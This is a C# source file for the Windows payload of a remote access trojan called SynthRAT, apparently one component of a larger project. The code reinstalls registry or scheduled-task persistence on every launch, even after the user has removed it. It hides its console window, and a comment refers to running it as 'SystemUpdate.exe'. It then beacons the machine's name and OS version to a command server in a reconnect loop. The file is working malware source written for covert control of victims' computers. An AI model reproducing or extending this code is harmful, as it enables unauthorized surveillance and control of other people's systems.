// SynthRAT/windows/payload/Program.cs
using System;
using System.IO;
using System.Runtime.InteropServices;
using System.Threading;
using System.Threading.Tasks;

namespace SynthRAT.Payload
{
    internal static class Program
    {
        private const string Host = BuildProps.ServerHost;
        private const int    Port = BuildProps.ServerPort;

        // ── Persistent device ID ─────────────────────────────────────────
        // Generated once, stored in %APPDATA%\SynthRAT\device_id.txt.
        // Reused across reconnects and reboots — so the listener always
        // sees the same device entry instead of creating a new one.
        private static string GetOrCreateDeviceId()
        {
            try
            {
                var dir = Path.Combine(
                    Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                    "SynthRAT");
                Directory.CreateDirectory(dir);
                var path = Path.Combine(dir, "device_id.txt");
                if (File.Exists(path))
                {
                    var existing = File.ReadAllText(path).Trim();
                    if (!string.IsNullOrEmpty(existing)) return existing;
                }
                var id = Guid.NewGuid().ToString();
                File.WriteAllText(path, id);
                return id;
            }
            catch
            {
                return Guid.NewGuid().ToString();
            }
        }

        // ── Entry point ──────────────────────────────────────────────────
        private static async Task<int> Main(string[] args)
        {
            // Single-instance guard. If another instance is already running,
            // just re-install persistence and exit (in case the user removed
            // the registry entry or the task while we were running).
            using var mutex = new Mutex(
                initiallyOwned: true,
                name: "Global\\SynthRAT_Payload",
                createdNew: out bool isFirst);

            if (!isFirst)
            {
                // Already running — make sure persistence is still in place
                try { StartupManager.Install(); } catch { }
                return 0;
            }

            // First launch of this session — install persistence.
            // Self-heals: even if the user deleted the registry key or
            // the scheduled task, this re-creates them on every start.
            try { StartupManager.Install(); } catch { }

            // Hide the console if launched from a terminal/script (the
            // EXE is a WinExe, so normally there's no console — this is
            // belt-and-suspenders for `cmd.exe /c SystemUpdate.exe`).
            try { Native.HideConsole(); } catch { }

            var deviceId = GetOrCreateDeviceId();
            using var cts = new CancellationTokenSource();

            // Allow graceful shutdown via Ctrl+C
            Console.CancelKeyPress += (_, e) =>
            {
                e.Cancel = true;
                cts.Cancel();
            };

            // ── Connection loop ─────────────────────────────────────────
            // Retry every 5 seconds. On every connect, send DEVICE line so
            // the listener always sees the device immediately.
            while (!cts.IsCancellationRequested)
            {
                try
                {
                    using var client = new ProtocolClient(Host, Port);
                    await client.ConnectAsync(cts.Token);

                    // Always send DEVICE on every connect — this is what
                    // makes the device appear in the listener's device list.
                    await client.SendAsync(
                        $"DEVICE|{deviceId}|Windows|{Environment.MachineName}|{Environment.OSVersion.VersionString}|0");

                    // Run until the socket dies or is cancelled
                    await client.RunAsync(cts.Token);
                }
                catch (OperationCanceledException)
                {
                    break;
                }
                catch
                {
                    // Any connection error — retry
                }

                if (cts.IsCancellationRequested) break;

                // Fast retry — 5s. Much better than the old 30-60s which
                // caused "payload takes minutes to appear" after relay
                // restarts or brief network drops.
                try
                {
                    await Task.Delay(TimeSpan.FromSeconds(5), cts.Token);
                }
                catch (OperationCanceledException)
                {
                    break;
                }
            }

            return 0;
        }
    }

    /// <summary>
    /// Win32 helpers for hiding the console window.
    /// </summary>
    internal static class Native
    {
        [DllImport("kernel32.dll")]
        private static extern IntPtr GetConsoleWindow();

        [DllImport("user32.dll")]
        private static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);

        public static void HideConsole()
        {
            try
            {
                var h = GetConsoleWindow();
                if (h != IntPtr.Zero) ShowWindow(h, 0); // SW_HIDE
            }
            catch { }
        }
    }
}
